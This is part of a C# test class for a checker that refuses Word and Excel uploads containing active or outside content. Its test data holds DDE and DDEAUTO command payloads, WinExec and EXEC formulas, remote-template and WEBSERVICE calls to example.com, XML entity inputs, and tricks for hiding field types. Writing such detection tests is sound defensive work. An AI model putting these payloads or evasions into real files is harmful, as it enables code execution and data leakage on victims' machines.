    [InlineData("file:///Users/../net/server/a.dotx", false)]
    [InlineData("file:///Users/%2E%2E/net/server/a.dotx", false)]
    [InlineData("file:///Volumes/share/a.dotx", false)]
    [InlineData("http:Users:jdoe:a.dotx", false)]
    [InlineData("ms word:Users:jdoe/a.dotx", false)]
    public async Task A_template_on_a_macs_own_drive_is_allowed(string target, bool isAccepted) =>
        Assert.Equal(isAccepted ? RecordFileRefusal.None : RecordFileRefusal.OfficeOutsideContent,
            (await CheckAsync(OfficeSamples.Word().Relationship("attachedTemplate", target, isExternal: true))).Refusal);

    [Theory]
    [InlineData("https://example.com/", true)]
    [InlineData(@"C:\Reports", true)]
    [InlineData(@"C:\", true)]
    [InlineData("x", true)]
    [InlineData(@"\\server\share", false)]
    [InlineData("//server/share", false)]
    [InlineData("/<!-- a -->/server/share", false)]
    [InlineData("file://server/share", false)]
    public async Task The_address_a_documents_links_start_from_is_no_servers(string address, bool isAccepted) =>
        Assert.Equal(isAccepted ? RecordFileRefusal.None : RecordFileRefusal.OfficeOutsideContent,
            (await CheckAsync(OfficeSamples.Word().Part("docProps/app.xml", $"<Properties><HyperlinkBase>{address}</HyperlinkBase></Properties>"))).Refusal);

    [Theory]
    [InlineData("<webPublishItem destinationFile=\"a\" autoRepublish=\"1\"/>", false)]
    [InlineData("<webPublishItem destinationFile=\"a\" autoRepublish=\"0\"/>", true)]
    [InlineData("<Schema ID=\"a\" SchemaRef=\"https://example.com/a.xsd\"/>", false)]
    [InlineData("<Schema ID=\"a\"/>", true)]
    public async Task A_workbooks_other_addresses_are_refused(string xml, bool isAccepted) =>
        Assert.Equal(isAccepted ? RecordFileRefusal.None : RecordFileRefusal.OfficeOutsideContent,
            (await CheckAsync(OfficeSamples.Excel().Part("xl/a.xml", $"<a>{xml}</a>"))).Refusal);

    [Fact]
    public async Task What_an_add_in_keeps_with_a_sheet_is_taken() =>
        Assert.True((await CheckAsync(OfficeSamples.Excel().Data("xl/customProperty1.bin", [65, 0, 66, 0],
            "application/vnd.openxmlformats-officedocument.spreadsheetml.customProperty").Relationship("customProperty", "customProperty1.bin"))).IsAccepted);

    [Theory]
    [InlineData("image", "https://example.com/pixel.png")]
    [InlineData("image", @"file://\\server\share\a.png")]
    [InlineData("attachedTemplate", "https://example.com/a.dotm")]
    [InlineData("attachedTemplate", @"\\server\share\a.dotm")]
    [InlineData("attachedTemplate", @"file:///\\server\share\a.dotm")]
    [InlineData("attachedTemplate", "file://server/share/a.dotm")]
    [InlineData("hyperlink", @"file:///\\server\share\a.docx")]
    [InlineData("hyperlink", "a.docx")]
    [InlineData("hyperlink", "ms-word:ofe|u|https://example.com/a.docm")]
    [InlineData("hyperlink", "javascript:alert(1)")]
    [InlineData("subDocument", "chapter.docx")]
    [InlineData("frame", "https://example.com/")]
    [InlineData("externalLinkPath", "Book2.xlsx")]
    [InlineData("mailMergeSource", @"file:///C:\people.xlsx")]
    [InlineData("anythingNew", "https://example.com/")]
    public async Task A_relationship_that_leads_outside_is_refused_unless_a_person_clicks_it(string type, string target)
    {
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word().Relationship(type, target, isExternal: true));
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Relationship(type, target, isExternal: true));
    }

    [Theory]
    [InlineData("oleObject", "https://example.com/a.hta")]
    [InlineData("aFChunk", "https://example.com/a.html")]
    public async Task An_object_or_file_from_outside_is_active(string type, string target) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Relationship(type, target, isExternal: true));

    [Theory]
    [InlineData("https://example.com/a.png")]
    [InlineData("//example.com/a.png")]
    [InlineData(@"\\server\share\a.png")]
    public async Task An_outside_address_in_a_relationship_that_says_it_is_inside_is_refused(string target) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word().Relationship("image", target));

    [Theory]
    [InlineData("externalLink", "application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml")]
    [InlineData("connections", "application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml")]
    [InlineData("queryTable", "application/vnd.openxmlformats-officedocument.spreadsheetml.queryTable+xml")]
    [InlineData("volatileDependencies", "application/vnd.openxmlformats-officedocument.spreadsheetml.volatileDependencies+xml")]
    public async Task A_workbooks_link_or_data_connection_is_refused(string relationship, string type)
    {
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Part("xl/other/a.xml", "<a/>", type));
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Part("xl/other/a.xml", "<a/>").Relationship(relationship, "other/a.xml"));
    }

    [Theory]
    [InlineData("<v:imagedata src=\"https://example.com/a.png\"/>")]
    [InlineData("<v:shape href=\"\\\\server\\share\\a.docx\"/>")]
    [InlineData("<v:imagedata o:href=\"https://example.com/a.png\" xmlns:o=\"urn:schemas-microsoft-com:office:office\"/>")]
    [InlineData("<v:fill o:althref=\"https://example.com/a.png\" xmlns:o=\"urn:schemas-microsoft-com:office:office\"/>")]
    public async Task An_older_drawing_that_names_its_picture_by_address_is_refused(string drawing) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word($"<w:p><w:r><w:pict>{drawing}</w:pict></w:r></w:p>"));

    [Theory]
    [InlineData("<w:mailMerge><w:connectString w:val=\"Provider=Microsoft.ACE.OLEDB.12.0\"/></w:mailMerge>")]
    [InlineData("<w:mailMerge><w:query w:val=\"SELECT * FROM a\"/></w:mailMerge>")]
    [InlineData("<w:mailMerge><w:dataSource/></w:mailMerge>")]
    [InlineData("<w:mailMerge><w:odso><w:udl w:val=\"Data Source=a\"/></w:odso></w:mailMerge>")]
    public async Task A_mail_merges_source_is_refused(string settings) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent,
            OfficeSamples.Word().Part("word/settings.xml", $"<w:settings {OfficeSamples.WordNamespaces}>{settings}</w:settings>"));

    // Word's fields

    [Theory]
    [InlineData("DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\"", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("  dde excel book1 ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" EMBED Package ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" CONTROL Forms.TextBox.1 ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" PRINT \"%!PS\" ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" INCLUDEPICTURE \"https://example.com/a.png\" \\d ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" INCLUDETEXT \"\\\\\\\\server\\\\share\\\\a.docx\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" LINK Excel.Sheet.8 \"c:\\\\a.xls\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" DATABASE \\d \"c:\\\\a.mdb\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" RD \"c:\\\\chapter.docx\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \"\\\\\\\\server\\\\share\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \\o \"https://example.com\" \"file:///c:/a.exe\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \\\\server\\share ", RecordFileRefusal.OfficeOutsideContent)]
    public async Task A_field_that_runs_or_fetches_is_refused_wherever_it_is(string instruction, RecordFileRefusal refusal)
    {
        var field = OfficeSamples.Field(instruction);
        await RefusedAsync(refusal, OfficeSamples.Word(field));
        await RefusedAsync(refusal, OfficeSamples.Word().Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}>{field}</w:hdr>", HeaderType));
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:fldSimple w:instr=\"{OfficeSamples.Xml(instruction)}\"/></w:p>"));
        // Inside another field's result, and inside its instruction.
        await RefusedAsync(refusal, OfficeSamples.Word(OfficeSamples.Field(" PAGE ").Replace("<w:r><w:t>result</w:t></w:r>", field)));
        await RefusedAsync(refusal, OfficeSamples.Word(OfficeSamples.Field(" IF ").Replace("<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r>", field)));
        // In a text box, and in an alternative Word may read.
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:r><mc:AlternateContent><mc:Choice Requires=\"wps\"><wps:txbx><w:txbxContent>{field}</w:txbxContent></wps:txbx></mc:Choice></mc:AlternateContent></w:r></w:p>"));
        // Deleted with changes tracked: one click brings it back.
        await RefusedAsync(refusal, OfficeSamples.Word(field.Replace("instrText", "delInstrText")));
        // With no field open and none closed.
        await RefusedAsync(refusal, OfficeSamples.Word(field.Replace("<w:r><w:fldChar w:fldCharType=\"end\"/></w:r>", "")));
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:r><w:instrText>{OfficeSamples.Xml(instruction)}</w:instrText></w:r></w:p>"));
    }

    [Theory]
    [InlineData("<w:r><w:instrText>DD</w:instrText></w:r><w:r><w:rPr><w:b/></w:rPr><w:instrText>EAUTO c:\\\\cmd.exe</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>D</w:instrText><w:instrText>DE</w:instrText></w:r><w:proofErr w:type=\"spellStart\"/><w:ins w:id=\"1\"><w:r><w:instrText>AUTO c</w:instrText></w:r></w:ins>")]
    public async Task A_field_type_split_over_runs_is_joined(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(FieldOf(runs)));

    [Theory]
    // The type comes from another field's result (QUOTE spells it in character codes).
    [InlineData("<w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText> QUOTE 68 68 69 </w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r><w:r><w:instrText> c</w:instrText></w:r>")]
    [InlineData("<w:fldSimple w:instr=\" QUOTE 68 68 69 \"/><w:r><w:instrText> c</w:instrText></w:r>")]
    // Half of it is somewhere Word may not read, or of a sort it may not join.
    [InlineData("<w:r><w:instrText>DD</w:instrText><mc:AlternateContent/><w:instrText>E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:drawing/><w:instrText>E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:t>E c</w:t></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:delInstrText>E c</w:delInstrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD&#x200B;E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD&#xAD;E c</w:instrText></w:r>")]
    public async Task A_field_whose_type_is_not_plainly_written_is_unreadable(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(FieldOf(runs)));

    [Theory]
    // Word reads one of the two, so a field that starts in one and goes on after it is read two ways.
    [InlineData("<mc:AlternateContent><mc:Choice Requires=\"wps\"><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r></mc:Choice></mc:AlternateContent><w:r><w:instrText> PAGE </w:instrText></w:r>")]
    [InlineData("<w:r><w:fldChar w:fldCharType=\"begin\"/><w:instrText> PAGE </w:instrText><mc:AlternateContent><mc:Fallback><w:fldChar w:fldCharType=\"separate\"/></mc:Fallback></mc:AlternateContent></w:r>")]
    [InlineData("<w:r><w:rPr><w:fldChar w:fldCharType=\"begin\"/></w:rPr></w:r>")]
    [InlineData("<w:r><w:fldChar w:fldCharType=\"start\"/></w:r>")]
    public async Task A_field_that_can_be_read_two_ways_is_unreadable(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word($"<w:p>{runs}</w:p>"));

    // Excel's formulas

    [Theory]
    [InlineData("cmd|'/c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("1+cmd|'/c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("\"a\"&MSEXCEL|'\\..\\cmd.exe /c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("'\\\\server\\share\\[Book.xlsx]Sheet1'!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("'https://example.com/[Book.xlsx]Sheet1'!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("'[Book.xlsx]Sheet1'!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("1+[Book.xlsx]Sheet1!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("1+[Book.xlsx]\u00DCbersicht!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xleta._xleta._xlfn.WEBSERVICE", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn._xlws.WEBSERVICE(A1)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.WEBSERVICE(\"https://example.com/?\"&A1)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.IMAGE(\"https://example.com/a.png\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("webservice (A1)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("RTD(\"a.b\",,\"c\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.IMPORTCSV(\"https://example.com/a.csv\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.MAP(A1,_xleta.WEBSERVICE)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("CALL(\"Kernel32\",\"WinExec\",\"JCJ\",\"calc\",0)", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("REGISTER.ID(\"a\",\"b\")", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("EXEC(\"calc\")", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("DDE(\"cmd\",\"/c calc\",\"!A0\")", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("\"never closed", RecordFileRefusal.OfficeUnreadable)]
    [InlineData("Table1[never closed", RecordFileRefusal.OfficeUnreadable)]
    public async Task A_formula_that_runs_or_fetches_is_refused_wherever_it_is(string formula, RecordFileRefusal refusal)
    {
        await RefusedAsync(refusal, OfficeSamples.Excel(Cell(formula)));
        await RefusedAsync(refusal, OfficeSamples.Excel(workbook: $"<definedNames><definedName name=\"a\">{OfficeSamples.Xml(formula)}</definedName></definedNames>"));
        await RefusedAsync(refusal, OfficeSamples.Excel().Part("xl/charts/chart1.xml", $"<c:chart xmlns:c=\"c\"><c:f>{OfficeSamples.Xml(formula)}</c:f></c:chart>", ChartType));
        await RefusedAsync(refusal, OfficeSamples.Excel().Part("xl/worksheets/sheet2.xml",
            $"<worksheet xmlns=\"{OfficeSamples.ExcelNamespace}\"><conditionalFormatting><cfRule><formula>{OfficeSamples.Xml(formula)}</formula></cfRule></conditionalFormatting></worksheet>"));
        // Split by a comment and a CDATA section, as XML lets text be.
        await RefusedAsync(refusal, OfficeSamples.Excel($"<row><c><f>{OfficeSamples.Xml(formula[..3])}<!-- a --><![CDATA[{formula[3..]}]]></f></c></row>"));
    }

    [Theory]
    [InlineData("<cfRule><colorScale><cfvo type=\"formula\" val=\"cmd|'/c calc'!A0\"/></colorScale></cfRule>", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("<sp textlink=\"'\\\\server\\share\\[b.xlsx]S'!A1\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<calculatedItem formula=\"_xlfn.WEBSERVICE(A1)\"/>", RecordFileRefusal.OfficeOutsideContent)]
    // A pivot table's calculated field names the table's columns, which may have a slash.
    [InlineData("<cacheField name=\"Rate\" formula=\"'Cleared/Closed'*2\"/>", RecordFileRefusal.None)]
    [InlineData("<cacheField name=\"Rate\" formula=\"cmd|'/c calc'!A0\"/>", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("<formControlPr fmlaLink=\"cmd|'/c calc'!A0\"/>", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("<controlPr linkedCell=\"cmd|'/c calc'!A0\"/>", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("<controlPr listFillRange=\"'\\\\server\\share\\[b.xlsx]S'!A1\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<cfRule><cfvo type=\"num\" val=\"0\"/><cfvo type=\"max\"/></cfRule><sp macro=\"[0]!Go\" textlink=\"$A$1\"/>", RecordFileRefusal.None)]
    // A newer rule keeps its formula one element further in.
    [InlineData("<formula1><f>Sheet1!$A$1</f></formula1>", RecordFileRefusal.None)]
    [InlineData("<formula1><f>cmd|'/c calc'!A0</f></formula1>", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("<formula1><f>1</f>cmd|'/c calc'!A0</formula1>", RecordFileRefusal.OfficeActiveContent)]
    // Excel leaves out an element it may ignore, and with it the quotes that would hide what is between them.
    [InlineData("<f><y:z xmlns:y=\"y\">\"</y:z>cmd|'/c calc'!A0<y:z xmlns:y=\"y\">\"</y:z></f>", RecordFileRefusal.OfficeUnreadable)]
    public async Task A_formula_kept_elsewhere_is_read_too(string part, RecordFileRefusal refusal) =>
        Assert.Equal(refusal, (await CheckAsync(OfficeSamples.Excel().Part("xl/drawings/a.xml", $"<a>{part}</a>"))).Refusal);

    // One reading only

    [Theory]
    // A made-up namespace Word ignores where the document says so: its "separate" mark would hide the rest of the type.
    [InlineData("<y:fldChar y:fldCharType=\"separate\" xmlns:y=\"urn:wordprocessingml\"/><w:instrText>D</w:instrText><w:instrText>DE c</w:instrText>")]
    // The other edition's namespace, whose elements a document may say to ignore too.
    [InlineData("<s:fldChar s:fldCharType=\"separate\" xmlns:s=\"http://purl.oclc.org/ooxml/wordprocessingml/main\"/><w:instrText>D</w:instrText><w:instrText>DE c</w:instrText>")]
    [InlineData("<w:fldChar fldCharType=\"separate\"/><w:instrText>D</w:instrText><w:instrText>DE c</w:instrText>")]
    [InlineData("<w:fldSimple s:instr=\"DDEAUTO c\" xmlns:s=\"http://purl.oclc.org/ooxml/wordprocessingml/main\"/>")]
    [InlineData("<w:fldSimple w:instr=\"PAGE\" instr=\"DDEAUTO c\"/>")]
    [InlineData("<w:fldSimple/>")]
    // Blanks at the ends of a text are dropped unless it says to keep them.
    [InlineData("<w:instrText>D </w:instrText><w:instrText>DEAUTO c</w:instrText>")]
    [InlineData("<w:instrText>D</w:instrText><w:instrText> DEAUTO c</w:instrText>")]
    [InlineData("<w:instrText>D</w:instrText><w:tab/><w:instrText>DEAUTO c</w:instrText>")]
    // Deleted with changes tracked, and what is left once the deletion is accepted.
    [InlineData("<w:delInstrText xml:space=\"preserve\">PAGE </w:delInstrText><w:instrText>DDEAUTO c</w:instrText>")]
    [InlineData("<w:instrText>D</w:instrText><w:delInstrText xml:space=\"preserve\"> </w:delInstrText><w:instrText>DEAUTO c</w:instrText>")]
    [InlineData("<w:instrText><w:proofErr/>DDEAUTO c</w:instrText>")]
    public async Task A_field_that_hides_its_type_is_unreadable(string instruction) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable,
            OfficeSamples.Word($"<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/>{instruction}<w:fldChar w:fldCharType=\"end\"/></w:r></w:p>"));

    [Theory]
    [InlineData("<w:instrText>PAGE</w:instrText>")]
    [InlineData("<w:instrText> PAGE </w:instrText>")]
    [InlineData("<w:instrText> PAGE  \\* MERGEFORMAT </w:instrText>")]
    [InlineData("<w:instrText> PAGE </w:instrText><w:instrText>\\* MERGEFORMAT</w:instrText>")]
    [InlineData("<w:instrText>MERGEFIELD Name</w:instrText>")]
    [InlineData("<w:instrText xml:space=\"preserve\"> MERGEFIELD </w:instrText><w:instrText>Name</w:instrText>")]
    public async Task A_field_written_without_keeping_its_blanks_is_taken_where_they_change_nothing(string instruction) =>
        Assert.True((await CheckAsync(OfficeSamples.Word(FieldOf($"<w:r>{instruction}</w:r>")))).IsAccepted);

    [Theory]
    [InlineData("<!DOCTYPE a [<!ENTITY b \"c\">]><a>&b;</a>")]
    [InlineData("<!DOCTYPE a SYSTEM \"https://example.com/a.dtd\"><a/>")]
    [InlineData("<?xml version=\"1.0\" encoding=\"utf-7\"?><a/>")]
    [InlineData("<?xml version=\"1.0\" encoding=\"windows-1252\"?><a/>")]
    [InlineData("<a><b></a>")]
    [InlineData("<a/><b/>")]
    [InlineData("not XML")]
    public async Task A_part_that_is_not_plain_well_formed_xml_in_utf8_is_unreadable(string xml) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", Encoding.UTF8.GetBytes(xml)));

    [Theory]
    [InlineData("<a>plain</a>", true)]
    [InlineData("<a>caf\u00E9</a>", false)]
    // A reader that drops the eighth bit would find markup in it.
    [InlineData("<a/><!-- \u00BC -->", false)]
    public async Task A_part_that_says_it_is_ascii_must_be(string xml, bool isAccepted) =>
        Assert.Equal(isAccepted ? RecordFileRefusal.None : RecordFileRefusal.OfficeUnreadable,
            (await CheckAsync(OfficeSamples.Word().Data("word/a.xml", Encoding.UTF8.GetBytes("<?xml version='1.0' encoding='us-ascii'?>" + xml)))).Refusal);

    [Fact]
    public async Task A_part_in_utf16_or_broken_utf8_is_unreadable()
    {
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", [0xFF, 0xFE, .. Encoding.Unicode.GetBytes("<a/>")]));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", [.. "<a>"u8, 0xC3, .. "</a>"u8]));
    }

    [Fact]
    public async Task A_part_with_no_content_type_is_unreadable() =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.unknown", [1, 2, 3]));

    [Theory]
    [InlineData("<Override PartName=\"/word/document.xml\" ContentType=\"application/xml\"/>")]
    [InlineData("<Default Extension=\"XML\" ContentType=\"text/plain\"/>")]
    [InlineData("<Other/>")]
    [InlineData("<a xmlns=\"b\"/>")]
    [InlineData("text")]
    [InlineData("<Default Extension=\"a\"/>")]
    public async Task A_content_type_list_with_two_answers_is_unreadable(string more) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "[Content_Types].xml", "</Types>", more + "</Types>"));

    [Fact]
    public async Task Relationships_with_two_main_parts_or_none_that_exists_are_not_read()
    {
        const string end = "</Relationships>";
        const string main = "<Relationship Id=\"a\" Type=\"http://purl.oclc.org/ooxml/officeDocument/relationships/officeDocument\" Target=\"word/other.xml\"/>";
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "_rels/.rels", end, main + end));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "_rels/.rels", "word/document.xml", "word/other.xml"));
    }

    // Bounded memory

    [Fact]
    public async Task Xml_that_would_take_unbounded_memory_is_unreadable()
    {
        // One tag of 3 MB, 1,100 elements deep, and 40,000 different names. Each part is kept large enough by a picture that
        // does not compress that the archive's own limit is not what refuses it.
        var picture = Noise(200 * 1024);
        foreach (var xml in new[]
                 {
                     $"<a b=\"{new string('c', 3 * 1024 * 1024)}\"/>",
                     string.Concat(Enumerable.Repeat("<a>", 1_100)) + string.Concat(Enumerable.Repeat("</a>", 1_100)),
                     $"<a>{string.Concat(Enumerable.Range(0, 40_000).Select(i => $"<b{i}/>"))}</a>",
                 })
            await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/media/a.png", picture, "image/png").Part("word/a.xml", xml));
    }

    [Fact]
    public async Task A_long_name_used_many_times_costs_no_more_than_a_short_one()
    {
        // A namespace of 900,000 characters, changed on each of 200,000 elements, took 11 seconds when each was searched. And a
        // content type as long, which each part that has it would search again.
        var name = "a" + new string('w', 900_000);
        var body = $"<w:p xmlns:a=\"{name}\">{string.Concat(Enumerable.Repeat("<a:x/><w:r/>", 100_000))}</w:p>";
        var document = OfficeSamples.Word(body).Data("word/media/a.png", Noise(200 * 1024), "image/png").Build();
        var stopwatch = Stopwatch.StartNew();

        Assert.True((await CheckAsync(document)).IsAccepted);
        Assert.True(stopwatch.Elapsed < TimeSpan.FromSeconds(5), $"Took {stopwatch.Elapsed}.");
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Default("a", "image/" + new string('a', 250)));
    }

    [Fact]
    public async Task Long_text_and_many_elements_are_only_read()
    {
        // 3 MB of text in one element, and 100,000 elements of one name: neither is held.
        var document = OfficeSamples.Word($"<w:p><w:r><w:t>{new string('a', 3 * 1024 * 1024)}</w:t></w:r></w:p>{string.Concat(Enumerable.Repeat("<w:p/>", 100_000))}")
            .Data("word/media/a.png", Noise(200 * 1024), "image/png");

        Assert.True((await CheckAsync(document)).IsAccepted);
    }

    [Fact]
    public async Task Fields_nested_past_what_word_opens_are_unreadable()
    {
        const string open = "<w:r><w:fldChar w:fldCharType=\"begin\"/><w:instrText>IF </w:instrText></w:r>";
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word($"<w:p>{string.Concat(Enumerable.Repeat(open, 101))}</w:p>"));
    }

    private static string Cell(string formula) => $"<row r=\"1\"><c r=\"A1\"><f>{OfficeSamples.Xml(formula)}</f><v>0</v></c></row>";

    private static string FieldOf(string runs) =>
        $"<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>{runs}<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>";

    /// <summary>The document with one part's text changed, written again whole.</summary>
    private static byte[] Changed(OfficeSamples document, string part, string text, string replacement) =>
        document.Package(e => e.Name != part
            ? e
            : e with { Data = Encoding.UTF8.GetBytes(Encoding.UTF8.GetString(e.Data).Replace(text, replacement, StringComparison.Ordinal)) }).Build();

    /// <summary>A picture's signature and bytes that do not compress, the same each time.</summary>
    private static byte[] Noise(int length)
    {
        var bytes = new byte[length];
        new Random(18).NextBytes(bytes);
        Png.AsSpan(0, 8).CopyTo(bytes);
        return bytes;
    }

    private static Task RefusedAsync(RecordFileRefusal refusal, OfficeSamples document) => RefusedAsync(refusal, document.Build());

    private static async Task RefusedAsync(RecordFileRefusal refusal, byte[] document)
    {
        var check = await CheckAsync(document);

        Assert.Equal((refusal, RecordFileKinds.OfficeDocument, (string?)null), (check.Refusal, check.Kind, check.ContentType));
    }

    private static Task<RecordFileCheck> CheckAsync(OfficeSamples document) => CheckAsync(document.Build());

    private static Task<RecordFileCheck> CheckAsync(byte[] document) =>
        RecordFileTypes.CheckAsync(new MemoryStream(document, writable: false), RecordFileKinds.All, CancellationToken.None);
}
